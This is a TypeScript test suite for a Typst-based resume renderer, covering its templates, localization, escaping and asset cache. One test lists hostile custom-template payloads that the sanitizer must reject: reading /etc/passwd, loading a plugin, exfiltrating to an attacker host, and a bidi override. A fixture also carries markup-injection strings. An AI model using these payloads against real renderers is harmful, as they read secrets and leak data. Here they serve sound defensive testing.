import { beforeEach, describe, expect, it, vi } from 'vitest';
import {
  DEFAULT_DESIGN_TOKENS,
  type CareerProfile,
  type DesignTokens,
  type LocaleCode,
} from '../src/types/career';
import { SAMPLE_CJK_PROFILE, SAMPLE_MAIN_PROFILE } from '../src/data/sampleProfiles';
import { getSectionHeading } from '../src/lib/locales';
import { sanitizeTemplateSource } from '../src/lib/texSanitizer';
import {
  clearCompilerCache,
  fetchWithCache,
  getCachedAsset,
  getCacheStats,
  putCachedAsset,
} from '../src/compilers/cache';
import { TYPST_TEMPLATES, renderTypstSource } from '../src/compilers/typst/templates';
import { compileTypst, renderFallbackSvgPages } from '../src/compilers/typst/compiler';

const EXPECTED_TEMPLATE_IDS = [
  'typst-classic-single',
  'typst-modern-sidebar',
  'typst-academic-cv',
  'typst-swiss-grid',
  'typst-executive-serif',
  'typst-tech-ats',
  'typst-compact-dense',
  'typst-split-header',
  'typst-timeline-narrative',
  'typst-cjk-bilingual',
] as const;

function buildHostileProfile(): CareerProfile {
  const longUrl =
    'https://example.org/' +
    'very-long-unbreakable-segment-'.repeat(8) +
    '?a=1&b=2#anchor';
  return {
    basics: {
      name: 'Dr. Alice #1 *Bold* _Under_ $Math$ <script> @ref \\ [br] ~tilde =eq //comment',
      nativeName: '張偉 / テスト / 홍길동 🚀 مرحبا',
      label: 'Staff Engineer — #set text(size: 99pt) & /* comment */ "quoted" `code`',
      email: 'alice+test@example.com',
      phone: '+1-555-0100 #ext',
      url: longUrl,
      pronouns: 'she/they',
      summary:
        'Built systems with #panic("boom"), $x^2 + y^2$, [brackets], <tags>, @labels, `backticks`, \\backslashes, ~tildes, =headings, and // inline comments.',
      location: {
        city: 'Hong Kong #SAR',
        region: 'HK',
        countryCode: 'HK',
      },
      profiles: [
        {
          id: 'p-1',
          network: 'GitHub',
          username: 'alice_#dev*',
          url: longUrl,
        },
      ],
    },
    work: [
      {
        id: 'w-hostile',
        company: 'Acme *Corp* & [Labs] // R&D',
        position: 'Principal #1 Architect <L8>',
        location: 'Remote ~ Global',
        url: longUrl,
        startDate: '2022-01',
        endDate: 'Present',
        summary: 'Led $10M+ migration with `zero` downtime = 99.99%.',
        highlights: [
          'Reduced latency by 50% using #rust_wasm & @edge_nodes [p99 < 5ms].',
          `Published spec at ${longUrl}`,
        ],
        compensation: '$999,999 TOP_SECRET_SALARY',
      },
    ],
    education: [
      {
        id: 'e-1',
        institution: 'University of [Examples] & Science',
        area: 'CS #Systems',
        studyType: 'Ph.D.',
        startDate: '2016',
        endDate: '2021',
        score: '4.0/4.0',
        thesis: 'On $O(n \\log n)$ & #safe_parsing',
        advisor: 'Prof. *Bob* _Smith_',
        honors: ['Best Thesis #1'],
        courses: ['CS101 <Intro>', 'CS202 =Adv'],
      },
    ],
    skills: [
      {
        id: 's-1',
        name: 'Languages & *Tools*',
        level: 'Expert',
        keywords: ['C++', 'C#', 'F#', 'Typst_0.13', '$bash', '@types'],
      },
    ],
    projects: [
      {
        id: 'pr-1',
        name: 'Project [Alpha] #1',
        description: 'Handles // comments and `backticks` safely.',
        highlights: ['Starred by 10k+ devs @github'],
        keywords: ['Rust', 'WASM'],
        url: longUrl,
      },
    ],
    publications: [
      {
        id: 'pub-1',
        title: 'Safe Parsing of #Hostile *Markup* in $O(n)$',
        authors: ['Alice #1', 'Bob _2_'],
        venue: 'Proc. of [SYS] @2025',
        date: '2025',
        doi: '10.1000/182_test#1',
        url: longUrl,
        type: 'conference',
        equalContribution: true,
        summary: 'Zero crashes on =headings and ~tildes.',
      },
    ],
    grants: [
      {
        id: 'gr-1',
        title: 'Grant #100 $500k',
        funder: 'NSF / Research',
        role: 'PI',
        amount: '$500,000',
        startDate: '2024',
        endDate: '2026',
        grantNumber: 'GR-2024_#9',
        summary: 'Supports ~open science.',
      },
    ],
    teaching: [
      {
        id: 'tc-1',
        course: 'CS 500: Compilers & *Safety*',
        institution: 'Tech Institute',
        role: 'Instructor',
        term: 'Fall 2024',
        summary: 'Covered escaping < > # $ @.',
      },
    ],
    talks: [
      {
        id: 'tk-1',
        title: 'Keynote: Why #Escaping Matters',
        event: 'WASM Summit @HK',
        location: 'Hong Kong',
        date: '2025-05',
        type: 'keynote',
        url: longUrl,
      },
    ],
    patents: [
      {
        id: 'pt-1',
        title: 'System for [Sandboxed] Compilation',
        patentNumber: 'US-9999999-B1',
        inventors: ['Alice #1'],
        filingDate: '2023',
        issueDate: '2025',
        status: 'granted',
      },
    ],
    service: [
      {
        id: 'sv-1',
        role: 'PC Chair #Security',
        organization: 'ACM',
        venue: 'CCS 2025',
        startDate: '2024',
        endDate: '2025',
        type: 'pc',
      },
    ],
    advising: [
      {
        id: 'ad-1',
        studentName: 'Student _X_',
        level: 'PhD',
        institution: 'Tech Institute',
        startDate: '2023',
        endDate: 'Present',
        thesisTitle: 'Verified *Parsers*',
        currentPlacement: 'Research Lab @Tokyo',
      },
    ],
    awards: [
      {
        id: 'aw-1',
        title: 'Best Paper #1 <Distinguished>',
        date: '2025',
        awarder: 'IEEE / ACM',
        summary: 'Awarded for $0-cost sandboxing.',
      },
    ],
    certificates: [
      {
        id: 'ce-1',
        name: 'Cert [Pro] #2',
        date: '2024',
        issuer: 'Security Org',
      },
    ],
    volunteer: [
      {
        id: 'vo-1',
        organization: 'Open *Docs* Initiative',
        position: 'Lead @APAC',
        startDate: '2021',
        highlights: ['Mentored 50+ students // annually'],
      },
    ],
    languages: [{ id: 'lg-1', language: 'Cantonese / 粵語', fluency: 'Native' }],
    interests: [{ id: 'in-1', name: 'Formal *Methods*', keywords: ['SMT', 'Coq/Rocq'] }],
    references: [
      {
        id: 'rf-1',
        name: 'Prof. Reference #1',
        affiliation: 'Global Univ',
        email: 'ref@example.edu',
        reference: 'Strongest recommendation [10/10].',
      },
    ],
  };
}

function buildEmptySectionsProfile(): CareerProfile {
  return {
    basics: {
      name: 'Minimal Candidate',
      label: 'Engineer',
      email: 'min@example.com',
      summary: '',
      location: {},
      profiles: [],
    },
    work: [],
    education: [],
    skills: [],
    projects: [],
    publications: [],
    grants: [],
    teaching: [],
    talks: [],
    patents: [],
    service: [],
    advising: [],
    awards: [],
    certificates: [],
    volunteer: [],
    languages: [],
    interests: [],
    references: [],
  };
}

/**
 * Checks bracket/brace balance in Typst source while ignoring escaped characters and string literals.
 */
function hasBalancedTypstDelimiters(source: string): boolean {
  let square = 0;
  let curly = 0;
  let inString = false;

  for (let i = 0; i < source.length; i++) {
    const ch = source[i];
    if (ch === '\\') {
      i += 1; // skip escaped char
      continue;
    }
    if (!inString && ch === '/' && source[i + 1] === '/') {
      // skip to end of line comment
      while (i < source.length && source[i] !== '\n') i++;
      continue;
    }
    if (ch === '"') {
      inString = !inString;
      continue;
    }
    if (inString) continue;

    if (ch === '[') square++;
    else if (ch === ']') square--;
    else if (ch === '{') curly++;
    else if (ch === '}') curly--;

    if (square < 0 || curly < 0) return false;
  }

  return !inString && square === 0 && curly === 0;
}

describe('Typst Templates: 10 Distinct Layout Archetypes', () => {
  it('exports exactly 10 predefined Typst templates with required IDs and unique archetypes', () => {
    expect(TYPST_TEMPLATES).toHaveLength(10);
    const ids = TYPST_TEMPLATES.map((t) => t.id);
    expect(ids).toEqual([...EXPECTED_TEMPLATE_IDS]);

    const archetypes = new Set(TYPST_TEMPLATES.map((t) => t.archetype));
    expect(archetypes.size).toBe(10);
    for (const tpl of TYPST_TEMPLATES) {
      expect(tpl.engine).toBe('typst');
      expect(tpl.supportsCjk).toBe(true);
    }
  });

  it('produces genuinely distinct structural Typst layouts across all 10 templates', () => {
    const rendered = new Map<string, string>();
    for (const id of EXPECTED_TEMPLATE_IDS) {
      const src = renderTypstSource(id, SAMPLE_MAIN_PROFILE, DEFAULT_DESIGN_TOKENS, 'en');
      rendered.set(id, src);
      expect(hasBalancedTypstDelimiters(src)).toBe(true);
      expect(sanitizeTemplateSource('typst', src).safe).toBe(true);
    }

    // All 10 outputs are unique
    expect(new Set(rendered.values()).size).toBe(10);

    // Verify specific distinct layout primitives per archetype
    expect(rendered.get('typst-classic-single')).toContain('#align(center)[');
    expect(rendered.get('typst-classic-single')).toContain('#classic-section(');

    expect(rendered.get('typst-modern-sidebar')).toContain('columns: (30%, 1fr)');
    expect(rendered.get('typst-modern-sidebar')).toContain('#sidebar-section(');

    expect(rendered.get('typst-academic-cv')).toContain('header: context {');
    expect(rendered.get('typst-academic-cv')).toContain('Journal Articles');
    expect(rendered.get('typst-academic-cv')).toContain('Conference Papers');
    expect(rendered.get('typst-academic-cv')).toContain('#table(');

    expect(rendered.get('typst-swiss-grid')).toContain('columns: (24%, 1fr)');
    expect(rendered.get('typst-swiss-grid')).toContain('#swiss-row(');

    expect(rendered.get('typst-executive-serif')).toContain('#let metric-card(');
    expect(rendered.get('typst-executive-serif')).toContain('stroke: (left: 3pt + accent');

    expect(rendered.get('typst-tech-ats')).toContain('#ats-section(');
    expect(rendered.get('typst-tech-ats')).toContain('#table(');

    expect(rendered.get('typst-compact-dense')).toContain('columns: (1.58fr, 1fr)');
    expect(rendered.get('typst-compact-dense')).toContain('#dense-section(');

    expect(rendered.get('typst-split-header')).toContain('fill: accent,');
    expect(rendered.get('typst-split-header')).toContain('columns: (1.45fr, 1fr)');

    expect(rendered.get('typst-timeline-narrative')).toContain('#timeline-item(');
    expect(rendered.get('typst-timeline-narrative')).toContain('#circle(radius: 3pt');

    expect(rendered.get('typst-cjk-bilingual')).toContain('#cjk-section(');
    expect(rendered.get('typst-cjk-bilingual')).toContain('Noto Sans CJK');
  });

  it('renders all professional and academic sections and omits private compensation', () => {
    const src = renderTypstSource(
      'typst-academic-cv',
      SAMPLE_MAIN_PROFILE,
      DEFAULT_DESIGN_TOKENS,
      'en'
    );

    // Verify representative content from all 18 sections appears
    expect(src).toContain('Dr. Linnea Chen');
    expect(src).toContain('Helix Compute Labs'); // work
    expect(src).toContain('Stanford University'); // education
    expect(src).toContain('Sub-Millisecond Speculative Consensus'); // publications
    expect(src).toContain('Deterministic Client-Side Publishing'); // grants
    expect(src).toContain('CS 244B: Distributed Systems Engineering'); // teaching
    expect(src).toContain('Zero-Server Typesetting'); // talks
    expect(src).toContain('US-11984321-B2'); // patents
    expect(src).toContain('Program Committee Member'); // service
    expect(src).toContain('Hana Sato'); // advising
    expect(src).toContain('PolyglotTeX-WASM'); // projects
    expect(src).toContain('Systems & Compilers'); // skills
    expect(src).toContain('ACM SOSP Best Paper Runner-Up'); // awards
    expect(src).toContain('Certified Cloud Security Architect'); // certificates
    expect(src).toContain('Women in Systems APAC'); // volunteer
    expect(src).toContain('Mandarin & Cantonese'); // languages
    expect(src).toContain('Typography & Open Science'); // interests
    expect(src).toContain('Prof. Elena Rostova'); // references

    // Compensation must NEVER leak into rendered resume
    expect(src).not.toContain('$410,000 TC');
    expect(src).not.toContain('$295,000 TC');
  });

  it('strictly respects DesignTokens (pageSize, marginPreset, colors, typography, sectionOrder)', () => {
    const customTokens: DesignTokens = {
      fontFamily: 'jetbrains',
      headingFont: 'georgia',
      accentColor: '#c026d3',
      textColor: '#111827',
      pageSize: 'a4',
      marginPreset: 'airy',
      fontSizePt: 11.5,
      lineHeight: 1.55,
      sectionSpacingPt: 15,
      sectionOrder: ['publications', 'education', 'work', 'skills'],
      showIcons: false,
    };

    const src = renderTypstSource('typst-classic-single', SAMPLE_MAIN_PROFILE, customTokens, 'en');
    expect(src).toContain('paper: "a4"');
    expect(src).toContain('margin: (x: 0.85in, y: 0.76in)');
    expect(src).toContain('rgb("#c026d3")');
    expect(src).toContain('rgb("#111827")');
    expect(src).toContain('#let body-size = 11.5pt');
    expect(src).toContain('#let line-height = 1.55');
    expect(src).toContain('#let section-gap = 15pt');
    expect(src).toContain('"JetBrains Mono"');
    expect(src).toContain('"Georgia"');

    // Verify sectionOrder ordering: publications before education before work before skills
    const pubPos = src.indexOf('#classic-section("Publications")');
    const eduPos = src.indexOf('#classic-section("Education")');
    const workPos = src.indexOf('#classic-section("Experience")');
    const skillPos = src.indexOf('#classic-section("Skills")');
    expect(pubPos).toBeGreaterThan(-1);
    expect(pubPos).toBeLessThan(eduPos);
    expect(eduPos).toBeLessThan(workPos);
    expect(workPos).toBeLessThan(skillPos);
  });

  it('supports CJK locales (zh-Hans, zh-Hant, ja, ko) with localized headings and CJK fonts across all 10 templates', () => {
    const locales: LocaleCode[] = ['zh-Hans', 'zh-Hant', 'ja', 'ko'];
    for (const locale of locales) {
      for (const id of EXPECTED_TEMPLATE_IDS) {
        const src = renderTypstSource(id, SAMPLE_CJK_PROFILE, DEFAULT_DESIGN_TOKENS, locale);
        expect(hasBalancedTypstDelimiters(src)).toBe(true);
        expect(src).toContain(getSectionHeading(locale, 'work'));
        expect(src).toContain(getSectionHeading(locale, 'publications'));
        expect(src).toContain('Noto Sans CJK');
      }
    }

    // Bilingual template displays localized + English subtitle when locale != en
    const bilingualZh = renderTypstSource(
      'typst-cjk-bilingual',
      SAMPLE_CJK_PROFILE,
      DEFAULT_DESIGN_TOKENS,
      'zh-Hant'
    );
    expect(bilingualZh).toContain('#cjk-section("工作經歷", "Experience")');
    expect(bilingualZh).toContain('陳思涵');
  });

  it('safely escapes all hostile Typst special characters, comments, and 200+ char URLs across all 10 templates', () => {
    const hostile = buildHostileProfile();

    for (const id of EXPECTED_TEMPLATE_IDS) {
      const src = renderTypstSource(id, hostile, DEFAULT_DESIGN_TOKENS, 'en');
      expect(hasBalancedTypstDelimiters(src)).toBe(true);
      expect(sanitizeTemplateSource('typst', src).safe).toBe(true);

      // Hostile Typst directives must be escaped, never live
      expect(src).toContain('\\#panic');
      expect(src).toContain('\\#set text');
      expect(src).toContain('\\$Math\\$');
      expect(src).toContain('\\*Bold\\*');
      expect(src).toContain('\\_Under\\_');
      expect(src).toContain('\\<script\\>');
      expect(src).toContain('\\@ref');
      expect(src).toContain('\\[br\\]');
      expect(src).toContain('\\~tilde');
      expect(src).toContain('\\=eq');
      expect(src).toContain('\\/\\/comment');
      expect(src).not.toContain('TOP_SECRET_SALARY');
    }
  });

  it('gracefully handles profiles with all empty sections across all 10 templates', () => {
    const empty = buildEmptySectionsProfile();
    for (const id of EXPECTED_TEMPLATE_IDS) {
      const src = renderTypstSource(id, empty, DEFAULT_DESIGN_TOKENS, 'en');
      expect(hasBalancedTypstDelimiters(src)).toBe(true);
      expect(src).toContain('Minimal Candidate');
      expect(src).not.toContain('"Experience"');
      expect(src).not.toContain('"Publications"');
    }
  });
});

describe('Typst Custom Template Sanitization & Compilation', () => {
  it('injects profile/tokens/headings safely into valid custom Typst templates', async () => {
    const custom = `
#set page(paper: "a4")
= {{name}}
#text(fill: accent)[#profile.basics.label]
#for job in profile.work [
  - #job.position at #job.company
]
`;
    const rendered = renderTypstSource(
      'typst-classic-single',
      SAMPLE_MAIN_PROFILE,
      DEFAULT_DESIGN_TOKENS,
      'en',
      custom
    );
    expect(rendered).toContain('#let profile =');
    expect(rendered).toContain('#let profile_json =');
    expect(rendered).toContain('#let tokens =');
    expect(rendered).toContain('#let headings =');
    expect(rendered).toContain('Dr. Linnea Chen');
    expect(rendered).not.toContain('$410,000 TC');

    const compiled = await compileTypst(
      'typst-classic-single',
      SAMPLE_MAIN_PROFILE,
      DEFAULT_DESIGN_TOKENS,
      'en',
      custom
    );
    expect(compiled.ok).toBe(true);
    expect(compiled.sourceCode).toContain('#let profile =');
  });

  it('blocks unsafe custom Typst primitives (plugin, fs/remote read, bidi override)', async () => {
    const payloads = [
      'let p = plugin("evil.wasm")\n= Hello',
      '#let secret = read("/etc/passwd")\n#secret',
      '#let leak = csv("../private.csv")',
      '#let remote = json("https://attacker.example/exfil")',
      '= Normal \u202E Trojan Source',
    ];

    for (const bad of payloads) {
      expect(() =>
        renderTypstSource('typst-classic-single', SAMPLE_MAIN_PROFILE, DEFAULT_DESIGN_TOKENS, 'en', bad)
      ).toThrow(/Unsafe custom Typst template rejected/);

      const result = await compileTypst(
        'typst-classic-single',
        SAMPLE_MAIN_PROFILE,
        DEFAULT_DESIGN_TOKENS,
        'en',
        bad
      );
      expect(result.ok).toBe(false);
      expect(result.error).toBeTruthy();
      expect(result.pdfBytes).toBeUndefined();
      expect(result.svgPages).toBeUndefined();
    }
  });

  it('surfaces warnings for infinite-loop hints while compiling valid fallback preview', async () => {
    const loopHint = `#let x = 1\n// while true guard\n#if false { while true { break } }\n= {{name}}`;
    const res = await compileTypst(
      'typst-classic-single',
      SAMPLE_MAIN_PROFILE,
      DEFAULT_DESIGN_TOKENS,
      'en',
      loopHint
    );
    expect(res.ok).toBe(true);
    expect(res.warnings.some((w) => w.includes('TYPST_INFINITE_LOOP_HINT'))).toBe(true);
  });

  it('compiles all 10 templates in headless fallback mode with valid SVG pages and PDF bytes', async () => {
    for (const id of EXPECTED_TEMPLATE_IDS) {
      const res = await compileTypst(id, SAMPLE_MAIN_PROFILE, DEFAULT_DESIGN_TOKENS, 'en');
      expect(res.ok).toBe(true);
      expect(res.engine).toBe('typst');
      expect(res.subEngine).toBe('svg-fallback');
      expect(res.svgPages && res.svgPages.length).toBeGreaterThanOrEqual(1);
      expect(res.svgPages?.[0]).toContain('<svg ');
      expect(res.svgPages?.[0]).toContain('</svg>');
      expect(res.pdfBytes).toBeInstanceOf(Uint8Array);
      const pdfHeader = new TextDecoder().decode(res.pdfBytes!.slice(0, 8));
      expect(pdfHeader).toBe('%PDF-1.4');
      expect(res.warnings.length).toBeGreaterThan(0);
    }
  });

  it('paginates 50+ overflowing items across multiple valid XML-escaped SVG pages', () => {
    const bigProfile: CareerProfile = JSON.parse(JSON.stringify(SAMPLE_MAIN_PROFILE));
    for (let i = 0; i < 55; i++) {
      bigProfile.work.push({
        id: `work-extra-${i}`,
        company: `Overflow Corp #${i} & <Co>`,
        position: `Engineer Level ${i}`,
        startDate: `2020-01`,
        endDate: `2021-01`,
        highlights: [
          `Delivered milestone ${i} with >99.9% reliability & "zero" regressions.`,
        ],
      });
    }

    const pages = renderFallbackSvgPages(
      'typst-academic-cv',
      bigProfile,
      DEFAULT_DESIGN_TOKENS,
      'en'
    );
    expect(pages.length).toBeGreaterThan(2);
    for (const svg of pages) {
      expect(svg).toContain('<svg ');
      expect(svg).toContain('</svg>');
      expect(svg).not.toContain('<Co>'); // XML-escaped
    }
    expect(pages[1]).toContain('Curriculum Vitae');
  });
});

describe('Compiler Asset Cache (OPFS / IndexedDB / Memory Fallback)', () => {
  beforeEach(async () => {
    await clearCompilerCache();
  });

  it('stores, retrieves, reports stats, and clears binary assets cleanly', async () => {
    const initial = await getCacheStats();
    expect(initial.entryCount).toBe(0);
    expect(initial.totalBytes).toBe(0);

    const payload = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]); // \0asm header
    await putCachedAsset('typst-wasm-test', payload, {
      url: 'https://cdn.example/typst.wasm',
      contentType: 'application/wasm',
    });

    const hit = await getCachedAsset('typst-wasm-test');
    expect(hit).toEqual(payload);

    const stats = await getCacheStats();
    expect(stats.entryCount).toBe(1);
    expect(stats.totalBytes).toBe(8);
    expect(stats.keys).toContain('typst-wasm-test');

    await clearCompilerCache();
    expect(await getCachedAsset('typst-wasm-test')).toBeNull();
    expect((await getCacheStats()).entryCount).toBe(0);
  });

  it('caches remote fetches, deduplicates concurrent requests, and surfaces HTTP errors', async () => {
    const fontBytes = new Uint8Array([79, 84, 84, 79, 1, 2, 3, 4]);
    const mockFetcher = vi.fn(async () => {
      return new Response(fontBytes, {
        status: 200,
        headers: { 'content-type': 'font/otf' },
      });
    });

    // Concurrent calls for the same URL should trigger only 1 network fetch
    const [r1, r2] = await Promise.all([
      fetchWithCache('https://cdn.example/NotoSansCJK.otf', {
        fetcher: mockFetcher as unknown as typeof fetch,
      }),
      fetchWithCache('https://cdn.example/NotoSansCJK.otf', {
        fetcher: mockFetcher as unknown as typeof fetch,
      }),
    ]);

    expect(mockFetcher).toHaveBeenCalledTimes(1);
    expect(r1.cacheHit).toBe(false);
    expect(r1.data).toEqual(fontBytes);
    expect(r2.data).toEqual(fontBytes);

    // Subsequent call should be an immediate cache hit without calling fetch again
    const r3 = await fetchWithCache('https://cdn.example/NotoSansCJK.otf', {
      fetcher: mockFetcher as unknown as typeof fetch,
    });
    expect(mockFetcher).toHaveBeenCalledTimes(1);
    expect(r3.cacheHit).toBe(true);
    expect(r3.sizeBytes).toBe(8);

    // HTTP 404 should reject cleanly without polluting cache
    const failingFetcher = vi.fn(async () => new Response('Not Found', { status: 404, statusText: 'Not Found' }));
    await expect(
      fetchWithCache('https://cdn.example/missing.wasm', {
        fetcher: failingFetcher as unknown as typeof fetch,
      })
    ).rejects.toThrow(/HTTP 404/);
    expect(await getCachedAsset('https://cdn.example/missing.wasm')).toBeNull();
  });
});
